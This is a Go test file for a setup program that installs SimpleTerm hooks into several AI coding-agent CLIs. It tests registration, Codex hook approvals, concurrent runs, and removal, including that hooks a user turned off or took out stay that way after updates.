	put(t, h.in(".codex", "config.toml"), "model = 'x'\n")
	want(t, Run(true), nil)
	// The file that makes an agent read the others comes last: where one before it does not go in, a
	// session never meets half of ours.
	_ = Remove()
	d = h.in(".claude", "skills", "simpleterm")
	if err := os.MkdirAll(filepath.Join(d, "hooks", "hooks.json"), 0o700); err != nil {
		t.Fatal(err)
	}
	h, _ = here()
	h.place(byName("claude-code"), h.in(".claude")).rec.Made = []string{"skills/simpleterm"}
	if r := Run(false); r.Agents[0].State == On || sys.IsFile(filepath.Join(d, ".claude-plugin", "plugin.json")) {
		t.Errorf("%+v", r.Agents[0])
	}
}

// stop stands in for an agent, to see what is there while setup is at it.
type stop struct {
	agent
	at func()
}

func (s stop) register(p *place) error { s.at(); return s.agent.register(p) }

// The switch is on before the first agent gets ours, so that a run that breaks off is finished by the
// next one without a tap.
func TestSwitchComesFirst(t *testing.T) {
	everyone(t)
	was := agents
	t.Cleanup(func() { agents = was })
	seen := false
	agents = slices.Clone(was)
	agents[0] = stop{was[0], func() { on := Switch(); seen = on != nil && *on }}
	want(t, Run(false), nil)
	if !seen {
		t.Error("the first agent was done before the switch was on")
	}
}

func TestTwoAtOnce(t *testing.T) {
	h := everyone(t)
	var wg sync.WaitGroup
	rs := make([]Report, 5)
	for k := range rs {
		wg.Go(func() { rs[k] = Run(false) })
	}
	wg.Wait()
	for _, r := range rs {
		want(t, r, nil)
	}
	if s, _, _ := read(h.in(".codex", "config.toml")); strings.Count(s, "[marketplaces.simpleterm]") != 1 {
		t.Errorf("registered more than once: %s", s)
	}
}

// Codex runs our hooks only as approved. The approval goes through Codex, for hooks that are ours to
// the letter, and counts once Codex says so.
func TestCodexApproval(t *testing.T) {
	for _, mode := range []string{"managed", "refuse", "old", "other", "ignored", "deaf"} {
		t.Run(mode, func(t *testing.T) {
			h := everyone(t)
			t.Setenv("SETUP_TEST_CODEX", mode)
			no := map[string]string{"codex": Half + " not-approved"}
			want(t, Run(false), no)
			want(t, Report{OK: true, Agents: Look()}, no)
			// (deaf: it takes the approval into its file and does not run them for all that.)
			if s, _, _ := read(h.in(".codex", "config.toml")); strings.Contains(s, "trusted_hash") != (mode == "deaf") {
				t.Errorf("approved something: %s", s)
			}
			t.Setenv("SETUP_TEST_CODEX", "")
			want(t, Run(true), nil)
		})
	}
	h := everyone(t)
	want(t, Run(false), nil)
	s, _, _ := read(h.in(".codex", "config.toml"))
	if n := strings.Count(s, "trusted_hash"); n != len(ourHooks()) || n != 11 || strings.Contains(s, "/x/hooks.json") {
		t.Errorf("%d approvals: %s", n, s)
	}
	// Every turn sweeps run/: what is known of Codex is not there.
	if err := os.RemoveAll(filepath.Join(h.st, "run")); err != nil {
		t.Fatal(err)
	}
	want(t, Report{OK: true, Agents: Look()}, nil)
	// What an update of the hooks leaves: an approval of others. state cannot see that in Codex's
	// file (#2098), so it goes by what Codex said last.
	h, _ = here()
	h.place(byName("codex"), h.in(".codex")).rec.Approved = "of others"
	if err := h.save(); err != nil {
		t.Fatal(err)
	}
	want(t, Report{OK: true, Agents: Look()}, map[string]string{"codex": Half + " not-approved"})
	want(t, Run(true), nil)
	// Its user took the approval back: Codex says so when asked, and state then knows.
	put(t, h.in(".codex", "config.toml"), strings.ReplaceAll(s, "sha256:", "sha256:0"))
	want(t, Report{OK: true, Agents: Look()}, nil)
	want(t, Status(), map[string]string{"codex": Half + " not-approved"})
	want(t, Report{OK: true, Agents: Look()}, map[string]string{"codex": Half + " not-approved"})
	// And gave it again.
	put(t, h.in(".codex", "config.toml"), s)
	want(t, Status(), nil)
	want(t, Report{OK: true, Agents: Look()}, nil)
}

// A Codex that does not let go of ours is told, also when its command says that all went well.
func TestCodexKeepsOurs(t *testing.T) {
	for _, c := range []struct{ mode, conf, why string }{{"keeps", "", "command-failed"}, {"says so", "", "command-failed"}, {"", "BROKEN = = [\n", "command-failed"}} {
		h := everyone(t)
		want(t, Run(false), nil)
		p := h.in(".codex", "config.toml")
		s, _, _ := read(p)
		put(t, p, s+c.conf)
		t.Setenv("SETUP_TEST_CODEX", c.mode)
		r := Remove()
		all := map[string]string{"codex": Half + " " + c.why}
		for _, a := range agents {
			if a.app() != "codex" {
				all[a.app()] = Missing
			}
		}
		want(t, r, all)
		var b strings.Builder
		r.Print(&b, "remove")
		if r.Done("remove") || strings.Contains(b.String(), "is out of every") || !Silent("claude-code") {
			t.Errorf("%q: %s", c.mode, b.String())
		}
		if a := Look()[1]; a.Agent != "codex" || a.State != Half {
			t.Errorf("state: %+v", a)
		}
		t.Setenv("SETUP_TEST_CODEX", "")
		put(t, p, s)
		if r := Remove(); !r.Done("remove") {
			t.Errorf("%+v", r)
		}
	}
}

func TestNoCommand(t *testing.T) {
	h := everyone(t)
	bin := filepath.Dir(find("codex"))
	find = sys.LookPath
	t.Setenv("PATH", h.in("nothing"))
	want(t, Run(false), map[string]string{"codex": Missing + " no-command"})
	want(t, Report{OK: true, Agents: Look()}, map[string]string{"codex": Missing + " no-command"})
	if sys.Windows {
		return
	}
	// Only the PATH that the user's own shell makes has it; an alias of that name is in the way of who asks
	// the shell for the command.
	sh := h.in("mysh")
	put(t, sh, "#!/bin/sh\necho 'Welcome to this server'\nPATH=/usr/bin:/bin:"+bin+"\nexport PATH\nalias codex='codex --yolo'\neval \"$4\"\necho bye\n")
	_ = os.Chmod(sh, 0o700)
	t.Setenv("SHELL", sh)
	widened = false
	want(t, Run(true), nil)
}

// Off in the agent, by its user: told as that and no failure, nothing written, nothing asked, and left so by
// every setup, an update too.
func TestOff(t *testing.T) {
	h := everyone(t)
	want(t, Run(false), nil)
	hooks := byName("grok-build").files()[0].text
	var lines []string
	for _, k := range hooksIn(hooks) {
		lines = append(lines, "global/simpleterm:"+snake(k.event)+"["+fmt.Sprint(k.group)+"].hooks["+fmt.Sprint(k.n)+"]")
	}
	if len(lines) != 13 || !slices.Contains(lines, "global/simpleterm:post_tool_use[0].hooks[0]") {
		t.Fatalf("%v", lines)
	}
	put(t, h.in(".claude", "settings.json"), "{\"enabledPlugins\":{\"simpleterm@skills-dir\":false}}")
	put(t, h.in(".copilot", "settings.json"), "{\"disableAllHooks\":true}")
	put(t, h.in(".gemini", "config", "config.json"), "{\"plugins\":{\"simpleterm-antigravity\":{\"enabled\":false}}}")
	put(t, h.in(".grok", "disabled-hooks"), strings.Join(lines, "\n")+"\n")
	put(t, h.in(".config", "opencode", "opencode.json"), "{\"plugins\":[\"x\",\"-simpleterm\"]}")
	conf := h.in(".codex", "config.toml")
	s, _, _ := read(conf)
	off := strings.Replace(s, "[plugins.\""+codexID+"\"]\nenabled = true", "[plugins.\""+codexID+"\"]\nenabled = false", 1)
	if off == s {
		t.Fatal(s)
	}
	put(t, conf, off)
	// What a version before put there, so that there is something to bring up to date.
	put(t, h.in(".codex", "plugins", "cache", "simpleterm", "simpleterm", "1.0.0", "hooks", "hooks.json"), "{}")
	before(t, h.in(".copilot", "hooks", "simpleterm.json"), "{\"was\":1}")
	log := os.Getenv("SETUP_TEST_LOG")
	_ = os.Remove(log)
	all := map[string]string{}
	for _, a := range agents {
		all[a.app()] = Off
	}
	was := tree(t, h)
	for name, r := range map[string]Report{"state": {OK: true, Agents: Look()}, "status": Status(), "setup": Run(false), "setup --if-on": Run(true)} {
		want(t, r, all)
		if (name == "setup" || name == "setup --if-on") && !r.Done("setup") {
			t.Errorf("%s: a failure", name)
		}
	}
	for p, s := range tree(t, h) {
		if !strings.HasPrefix(p, ".simpleterm/") && was[p] != s {
			t.Errorf("wrote %s", p)
		}
	}
	if s, there, _ := read(log); there {
		t.Errorf("asked Codex: %s", s)
	}
	if r := Remove(); !r.Done("remove") {
		t.Errorf("%+v", r)
	}
	// Every hook off, before ours was there: the same.
	h = everyone(t)
	put(t, h.in(".codex", "config.toml"), "[features]\nhooks = false\n")
	want(t, Run(false), map[string]string{"codex": Off})
	put(t, h.in(".codex", "config.toml"), "")
	want(t, Run(true), nil)
}

// What its user turned off in an agent, or took out of it, stays so: an update changes nothing there. Their own
// setup puts back what was taken out, and leaves off what is off, also after SimpleTerm was off on this host.
func TestStaysOffAndOut(t *testing.T) {
	conf := filepath.Join(".codex", "config.toml")
	write := func(rel, s string) func(t *testing.T, h *host) {
		return func(t *testing.T, h *host) { put(t, h.in(rel), s) }
	}
	edit := func(rel, a, b string) func(t *testing.T, h *host) {
		return func(t *testing.T, h *host) {
			s, _, _ := read(h.in(rel))
			if !strings.Contains(s, a) {
				t.Fatalf("no %q in %s", a, s)
			}
			put(t, h.in(rel), strings.Replace(s, a, b, 1))
		}
	}
	gone := func(rel ...string) func(t *testing.T, h *host) {
		return func(t *testing.T, h *host) {
			p := h.in(rel...)
			_, err := os.Lstat(p)
			if err = errors.Join(err, os.RemoveAll(p)); err != nil {
				t.Fatal(err)
			}
		}
	}
	codexDoes := func(args ...string) func(t *testing.T, h *host) {
		return func(t *testing.T, h *host) {
			if err := h.run(byName("codex"), []string{"CODEX_HOME=" + h.in(".codex")}, args...); err != nil {
				t.Fatal(err)
			}
		}
	}
	var lines []string
	for _, k := range hooksIn(byName("grok-build").files()[0].text) {
		lines = append(lines, "global/simpleterm:"+snake(k.event)+"["+fmt.Sprint(k.group)+"].hooks["+fmt.Sprint(k.n)+"]")
	}
	entry := "[plugins.\"" + codexID + "\"]\nenabled = "
	for _, c := range []struct {
		app, name string
		out       bool
		do        func(t *testing.T, h *host)
	}{
		{"claude-code", "off", false, write(filepath.Join(".claude", "settings.json"), "{\"enabledPlugins\":{\"simpleterm@skills-dir\":false}}")},
		{"claude-code", "out", true, gone(".claude", "skills", "simpleterm")},
		{"codex", "off", false, edit(conf, entry+"true", entry+"false")},
		{"codex", "out", true, codexDoes("plugin", "remove", codexID)},
		{"codex", "marketplace out", true, codexDoes("plugin", "marketplace", "remove", "simpleterm")},
		{"codex", "out, the approvals too", true, func(t *testing.T, h *host) {
			codexDoes("plugin", "remove", codexID)(t, h)
			s, _, _ := read(h.in(conf))
			at := strings.Index(s, "[hooks.state.")
			if at < 0 || strings.Contains(s[at:], "[marketplaces.") {
				t.Fatal(s)
			}
			put(t, h.in(conf), s[:at])
		}},
		{"antigravity", "off", false, write(filepath.Join(".gemini", "config", "config.json"), "{\"plugins\":{\"simpleterm-antigravity\":{\"enabled\":false}}}")},
		{"antigravity", "out", true, gone(".gemini", "config", "plugins", "simpleterm-antigravity")},
		{"grok-build", "off", false, write(filepath.Join(".grok", "disabled-hooks"), strings.Join(lines, "\n")+"\n")},
		{"grok-build", "out", true, gone(".grok", "hooks", "simpleterm.json")},
		{"opencode", "off", false, write(filepath.Join(".config", "opencode", "opencode.json"), "{\"plugins\":[\"-simpleterm\"]}")},
		{"opencode", "out", true, gone(".config", "opencode", "plugins", "simpleterm")},
		{"copilot-cli", "off", false, write(filepath.Join(".copilot", "settings.json"), "{\"disableAllHooks\":true}")},
		{"copilot-cli", "out", true, gone(".copilot", "hooks", "simpleterm.json")},
	} {
		t.Run(c.app+" "+c.name, func(t *testing.T) {
			h := everyone(t)
			want(t, Run(false), nil)
			c.do(t, h)
			is, then := map[string]string{c.app: Off}, map[string]string{c.app: Off}
			if c.out {
				is[c.app], then = Off+" taken-out", nil
			}
			was := tree(t, h)
			want(t, Report{OK: true, Agents: Look()}, is)
			want(t, Status(), is)
			for range 2 {
				r := Run(true)
				want(t, r, is)
				if !r.Done("setup") {
					t.Error("a failure")
				}
			}
			for p, s := range tree(t, h) {
				if was[p] != s {
					t.Errorf("an update wrote %s", p)
				}
			}
			if r := Remove(); !r.Done("remove") {
				t.Errorf("%+v", r)
			}
			want(t, Run(false), then)
			want(t, Run(true), then)
			if c.out {
				c.do(t, h)
				want(t, Run(true), is)
				want(t, Run(false), nil)
			}
		})
	}
}

// Codex, turned on again by its user there after SimpleTerm came back off: the next update has it approved.
func TestCodexOnAgain(t *testing.T) {
	h := everyone(t)
	want(t, Run(false), nil)
	conf, entry := h.in(".codex", "config.toml"), "[plugins.\""+codexID+"\"]\nenabled = "
	s, _, _ := read(conf)
	put(t, conf, strings.Replace(s, entry+"true", entry+"false", 1))
	_ = Remove()
	want(t, Run(false), map[string]string{"codex": Off})
	if s, _, _ = read(conf); !strings.Contains(s, entry+"false") {
		t.Fatalf("not there to be turned on: %s", s)
	}
	put(t, conf, strings.Replace(s, entry+"false", entry+"true", 1))
	want(t, Run(true), nil)
	_ = Remove()
	want(t, Run(false), nil)
}

// Taken out, and every hook off in the agent as well: off is what is told, for setup would bring nothing back. Once
// they are on again there, it is taken out.
func TestOutAndOff(t *testing.T) {
	h := everyone(t)
	want(t, Run(false), nil)
	if err := os.Remove(h.in(".copilot", "hooks", "simpleterm.json")); err != nil {
		t.Fatal(err)
	}
	put(t, h.in(".copilot", "settings.json"), "{\"disableAllHooks\":true}")
	want(t, Run(true), map[string]string{"copilot-cli": Off})
	want(t, Run(false), map[string]string{"copilot-cli": Off})
	put(t, h.in(".copilot", "settings.json"), "{}")
	want(t, Run(true), map[string]string{"copilot-cli": Off + " taken-out"})
	want(t, Run(false), nil)
}

// What was not taken out comes back: what a run that broke off had not written yet, ours in an agent that was away
// with its whole folder and is there again, and in a Codex whose settings are another file.
func TestGoneIsNotTakenOut(t *testing.T) {
	h := everyone(t)
	was := saveFile
	t.Cleanup(func() { saveFile = was })
	saveFile = func(path string, b []byte, o sys.SaveOpts) (string, error) {
		if strings.Contains(path, "skills") {
			return "", fs.ErrPermission
		}
		return was(path, b, o)
	}
	want(t, Run(false), map[string]string{"claude-code": Missing + " permission"})
	saveFile = was
	want(t, Run(true), nil)
	if err := os.RemoveAll(h.in(".claude")); err != nil {
		t.Fatal(err)
	}
	if r := Run(true); len(r.Agents) != 5 {
		t.Fatalf("%+v", r)
	}
	put(t, h.in(".claude", "settings.json"), "{}")
	want(t, Run(true), nil)
	put(t, h.in(".codex", "config.toml"), "# mine, from before\nmodel = 'x'\n")
	want(t, Report{OK: true, Agents: Look()}, map[string]string{"codex": Missing})
	want(t, Run(true), nil)
	if err := os.RemoveAll(h.in(".codex")); err != nil {
		t.Fatal(err)
	}
	put(t, h.in(".codex", "config.toml"), "")
	want(t, Run(true), nil)
}

// Their own setup, killed half way: what it was to put back and had not yet, the next update does.
func TestPutBackAndKilled(t *testing.T) {
	h := everyone(t)
	want(t, Run(false), nil)
	if err := h.run(byName("codex"), []string{"CODEX_HOME=" + h.in(".codex")}, "plugin", "remove", codexID); err != nil {
		t.Fatal(err)
	}
	for _, p := range []string{h.in(".gemini", "config", "plugins", "simpleterm-antigravity"), h.in(".grok", "hooks", "simpleterm.json")} {
		if err := os.RemoveAll(p); err != nil {
			t.Fatal(err)
		}
	}
	out := map[string]string{"codex": Off + " taken-out", "antigravity": Off + " taken-out", "grok-build": Off + " taken-out"}
	want(t, Run(true), out)
	was := agents
	t.Cleanup(func() { agents = was })
	agents = slices.Clone(was)
	at := slices.IndexFunc(was, func(a agent) bool { return a.app() == "codex" })
	agents[at] = stop{was[at], func() { panic("killed") }}
	func() {
		defer func() {
			if recover() == nil {
				t.Error("not killed")
			}
		}()
		Run(false)
	}()
	agents = was
	want(t, Run(true), nil)
}

// One of our hooks turned off: the rest is on, and setup, an update too, leaves that one off.
func TestPartlyOff(t *testing.T) {
	h := everyone(t)
	want(t, Run(false), nil)
	put(t, h.in(".grok", "disabled-hooks"), "global/other:stop[0].hooks[0]\nglobal/simpleterm:stop[0].hooks[0]\n")
	conf, key := h.in(".codex", "config.toml"), "[hooks.state.\""+codexID+":hooks/hooks.json:stop:0:0\"]\n"
	s, _, _ := read(conf)
	put(t, conf, strings.Replace(s, key, key+"enabled = false\n", 1))
	part := map[string]string{"grok-build": On + " partly-off", "codex": On + " partly-off"}
	want(t, Report{OK: true, Agents: Look()}, part)
	want(t, Status(), part)
	put(t, h.in(".codex", "plugins", "cache", "simpleterm", "simpleterm", "1.0.0", "hooks", "hooks.json"), "{}")
	r := Run(true)
	want(t, r, part)
	if !r.Done("setup") {
		t.Error("a failure")
	}
	if s, _, _ := read(conf); strings.Count(s, "enabled = false") != 1 {
		t.Errorf("turned on again: %s", s)
	}
}

// A child of Codex's server (the git it starts) can hold its output long after it: nobody waits for that.
func TestServerThatLeavesAChild(t *testing.T) {
	everyone(t)
	t.Setenv("SETUP_TEST_CODEX", "leaves a child")
	sitting := os.Getenv("SETUP_TEST_LOG") + ".sit"
	want(t, Run(false), nil)
	if !sys.IsFile(sitting) {
		why, _, _ := read(sitting + ".err")
		t.Error("waited until the child ended, or it never ran", why)
	}
	put(t, sitting+".stop", "")
	for k := 0; k < 300 && sys.IsFile(sitting); k++ {
		time.Sleep(50 * time.Millisecond)
	}
	if sys.Windows {
		time.Sleep(time.Second) // (its program is in a folder that goes with the test)
	}
}

// While a Claude Code is open its folder stays, empty: without it that session shows an error at
// every hook.
func TestRemoveUnderAnOpenClaude(t *testing.T) {
	h := everyone(t)
	want(t, Run(false), nil)
	put(t, h.in(".claude", "sessions", fmt.Sprint(os.Getpid())+".json"), "{}")
	_ = Remove()
	d := h.in(".claude", "skills", "simpleterm")
	if es, err := os.ReadDir(d); err != nil || len(es) != 0 {
		t.Errorf("%v %v", es, err)
	}
	_ = os.Remove(h.in(".claude", "sessions", fmt.Sprint(os.Getpid())+".json"))
	if _ = Remove(); sys.IsDir(d) {
		t.Error("the folder stayed")
	}
}

// The plugin of before goes once ours is there; where it cannot be taken away, ours is there and setup
// says so.
func TestOldPlugin(t *testing.T) {
	h := everyone(t)
	put(t, h.in(".codex", "config.toml"), "model = 'x'\n[marketplaces.simpleterm-agent-hooks]\nsource = 'y'\n[plugins.\"simpleterm@simpleterm-agent-hooks\"]\nenabled = true\n")
	put(t, h.in(".claude", "plugins", "installed_plugins.json"), "{\"plugins\":{\"simpleterm@simpleterm-agent-hooks\":[{}]}}")
	put(t, h.in(".gemini", "config", "plugins", agyName, "plugin.json"), "{\"name\":\""+agyName+"\",\"version\":\"0.19.1\"}")
	put(t, h.in(".simpleterm", "src", "plugins", "x"), "")
	put(t, h.in(".simpleterm", "reinstall"), "v=1\n")
	r := Run(false)
	want(t, r, map[string]string{"claude-code": Half + " no-command"})
	if s, _, _ := read(h.in(".codex", "config.toml")); strings.Contains(s, oldMarket) || !strings.HasPrefix(s, "model = 'x'\n") {
		t.Errorf("config.toml: %s", s)
	}
	if !sys.IsFile(h.in(".claude", "skills", "simpleterm", "hooks", "hooks.json")) || sys.IsDir(h.in(".simpleterm", "src")) || sys.IsFile(h.in(".simpleterm", "reinstall")) {
		t.Error("ours is not there, or the rest of the old one is")
	}
}

func TestLockIsRenewed(t *testing.T) {
	if testing.Short() {
		t.Skip()
	}
	p := filepath.Join(t.TempDir(), "lock")
	free, err := hold(p, time.Second)
	if err != nil {
		t.Fatal(err)
	}
	old := time.Now().Add(-time.Hour)
	_ = os.Chtimes(p, old, old)
	time.Sleep(3500 * time.Millisecond)
	if st, err := os.Stat(p); err != nil || time.Since(st.ModTime()) > time.Minute {
		t.Errorf("%v %v", st, err)
	}
	free()
	if sys.IsFile(p) {
		t.Error("still held")
	}
}

// One agent alone: out of it, the others stay; no update brings it back, and it comes back alone.
func TestOne(t *testing.T) {
	for _, a := range agents {
		t.Run(a.app(), func(t *testing.T) {
			h := everyone(t)
			if r := One(a.app(), false); r.OK || r.Error != "off" {
				t.Fatalf("SimpleTerm is not on here: %+v", r)
			}
			want(t, Run(false), nil)
			out := map[string]string{a.app(): Off + " taken-out"}
			r := One(a.app(), false)
			want(t, r, out)
			if !r.DoneOne(a.app(), false) || r.DoneOne("codex", false) != (a.app() == "codex") {
				t.Errorf("%+v", r)
			}
			for _, b := range agents {
				if Silent(b.app()) != (b.app() == a.app()) {
					t.Errorf("%s: silent %v", b.app(), Silent(b.app()))
				}
			}
			was := tree(t, h)
			want(t, One(a.app(), false), out)
			want(t, Run(true), out)
			for p, s := range tree(t, h) {
				if was[p] != s {
					t.Errorf("an update wrote %s", p)
				}
			}
			r = One(a.app(), true)
			want(t, r, nil)
			if !r.DoneOne(a.app(), true) || Silent(a.app()) {
				t.Errorf("%+v", r)
			}
			// Out again, and back with their own setup.
			want(t, One(a.app(), false), out)
			want(t, Run(false), nil)
			_ = One(a.app(), false)
			if r := Remove(); !r.Done("remove") {
				t.Errorf("%+v", r)
			}
		})
	}
	_ = everyone(t)
	if r := One("gemini", true); r.OK || r.Error != "bad-agent" {
		t.Errorf("%+v", r)
	}
}

func TestOneEdgeCases(t *testing.T) {
	t.Run("codex-without-trusted-hash", func(t *testing.T) {
		h := everyone(t)
		// Codex config has no trusted_hash yet (missing / not-approved); remove --agent still holds taken-out.
		t.Setenv("SETUP_TEST_CODEX", "refuse")
		_ = Run(false) // Codex ends Half/not-approved without trusted_hash
		t.Setenv("SETUP_TEST_CODEX", "")
		r := One("codex", false)
		out := map[string]string{"codex": Off + " taken-out"}
		want(t, r, out)
		if !r.DoneOne("codex", false) || !Silent("codex") {
			t.Fatalf("expected taken-out silent codex: %+v", r)
		}
		// Even if config.toml is wiped of hooks.state and setup --if-on runs, codex stays opted out.
		put(t, h.in(".codex", "config.toml"), "# mine\nmodel = 'x'\n")
		want(t, Run(true), out)
	})

	t.Run("all-off-remove-fails-not-off", func(t *testing.T) {
		h := everyone(t)
		want(t, Run(false), nil)
		// Disable plugin in Codex AND break codex command so remove fails.
		conf := h.in(".codex", "config.toml")
		cur, _, _ := read(conf)
		put(t, conf, cur+"\nBROKEN\n[plugins.\""+codexID+"\"]\nenabled = false\n")
		r := One("codex", false)
		if r.DoneOne("codex", false) {
			t.Fatalf("failed remove --agent reported done: %+v", r)
		}
		var got Agent
		for _, a := range r.Agents {
			if a.Agent == "codex" {
				got = a
			}
		}
		if got.State != Half || got.Why != "command-failed" {
			t.Fatalf("expected Half + command-failed, got %+v", got)
		}
	})

	t.Run("taken-out-then-foreign-file-fails-setup", func(t *testing.T) {
		h := everyone(t)
		want(t, Run(false), nil)
		want(t, One("claude-code", false), map[string]string{"claude-code": Off + " taken-out"})
		// User places their own file in our folder while opted out.
		put(t, h.in(".claude", "skills", "simpleterm", "MINE.md"), "theirs")
		r := One("claude-code", true)
		if r.DoneOne("claude-code", true) {
			t.Fatalf("setup --agent onto foreign folder reported done: %+v", r)
		}
		var got Agent
		for _, a := range r.Agents {
			if a.Agent == "claude-code" {
				got = a
			}
		}
		if got.State == Off || got.Why != "not-ours" {
			t.Fatalf("expected non-Off + not-ours, got %+v", got)
		}
	})

	t.Run("absent-agent-not-done-on-setup", func(t *testing.T) {
		h := everyone(t)
		_ = os.RemoveAll(h.in(".copilot"))
		if r := Run(false); !r.OK {
			t.Fatalf("Run failed: %+v", r)
		}
		r := One("copilot-cli", true)
		if r.DoneOne("copilot-cli", true) {
			t.Fatalf("setup --agent on absent agent reported done: %+v", r)
		}
		if !r.DoneOne("copilot-cli", false) {
			t.Fatalf("remove --agent on absent agent should be done: %+v", r)
		}
	})

	t.Run("binary-without-config-dir-stays-opted-out", func(t *testing.T) {
		h := everyone(t)
		_ = os.RemoveAll(h.in(".claude"))
		bin := h.in(".local", "bin", "claude")
		if sys.Windows {
			bin += ".exe"
		}
		put(t, bin, "#!/bin/sh\n")
		_ = os.Chmod(bin, 0o700)
		if r := Run(false); !r.OK {
			t.Fatalf("Run failed: %+v", r)
		}
		// Remove .claude dir and opt out while ~/.local/bin/claude still exists.
		_ = os.RemoveAll(h.in(".claude"))
		want(t, One("claude-code", false), map[string]string{"claude-code": Off + " taken-out"})
		want(t, Run(true), map[string]string{"claude-code": Off + " taken-out"})
	})

	t.Run("print-last-agent-removed-not-error", func(t *testing.T) {
		h := everyone(t)
		for _, p := range []string{".codex", ".gemini", ".grok", ".copilot", ".config"} {
			_ = os.RemoveAll(h.in(p))
		}
		find = func(string) string { return "" }
		_ = Run(false)
		r := One("claude-code", false)
		var b strings.Builder
		r.Print(&b, "remove")
		if strings.Contains(b.String(), "SimpleTerm is off here") {
			t.Fatalf("false remove-all error printed on remove --agent: %s", b.String())
		}
		if !strings.Contains(b.String(), "No coding agent is connected with SimpleTerm.") {
			t.Fatalf("expected neutral summary, got: %s", b.String())
		}
	})

	t.Run("never-started-command-only-stays-opted-out", func(t *testing.T) {
		h := everyone(t)
		// Copilot installed on PATH (hasCommand == true) without ~/.copilot folder yet.
		_ = os.RemoveAll(h.in(".copilot"))
		t.Setenv("SETUP_TEST_COPILOT", "GitHub Copilot CLI 0.1.0")
		copBin := filepath.Join(h.home, "bin", "copilot")
		if sys.Windows {
			copBin += ".exe"
		}
		self, err := os.Executable()
		if err != nil {
			t.Fatal(err)
		}
		if os.Link(self, copBin) != nil {
			b, rerr := os.ReadFile(self)
			if rerr != nil {
				t.Fatal(rerr)
			}
			put(t, copBin, string(b))
			_ = os.Chmod(copBin, 0o700)
		}
		prev := find
		find = func(n string) string {
			if n == "copilot" {
				return copBin
			}
			return prev(n)
		}
		want(t, Run(false), nil)
		// remove --agent deletes our empty ~/.copilot dir (Made contains "."); Out must still hold!
		out := map[string]string{"copilot-cli": Off + " taken-out"}
		want(t, One("copilot-cli", false), out)
		if sys.IsDir(h.in(".copilot")) {
			t.Fatal("expected empty ~/.copilot created by setup to be removed")
		}
		// Look() and setup --if-on must keep copilot-cli opted out instead of reinstalling it.
		var sawCopilot *Agent
		for _, a := range Look() {
			if a.Agent == "copilot-cli" {
				cp := a
				sawCopilot = &cp
			}
		}
		if sawCopilot == nil || sawCopilot.State != Off || sawCopilot.Why != "taken-out" {
			t.Fatalf("Look() dropped or misreported never-started opted-out copilot-cli: %+v", sawCopilot)
		}
		want(t, Run(true), out)
		if sys.IsDir(h.in(".copilot")) {
			t.Fatal("setup --if-on reinstalled opted-out copilot-cli")
		}
		// Explicit setup --agent brings it back.
		r := One("copilot-cli", true)
		want(t, r, nil)
		if !r.DoneOne("copilot-cli", true) {
			t.Fatalf("setup --agent copilot-cli failed: %+v", r)
		}
		// If opt-out persists and the binary is later uninstalled, setup --agent must prune and NOT recreate empty dir.
		want(t, One("copilot-cli", false), out)
		find = prev
		r = One("copilot-cli", true)
		if r.DoneOne("copilot-cli", true) || sys.IsDir(h.in(".copilot")) {
			t.Fatalf("uninstalled opted-out copilot-cli was recreated or reported done: %+v", r)
		}
	})
}
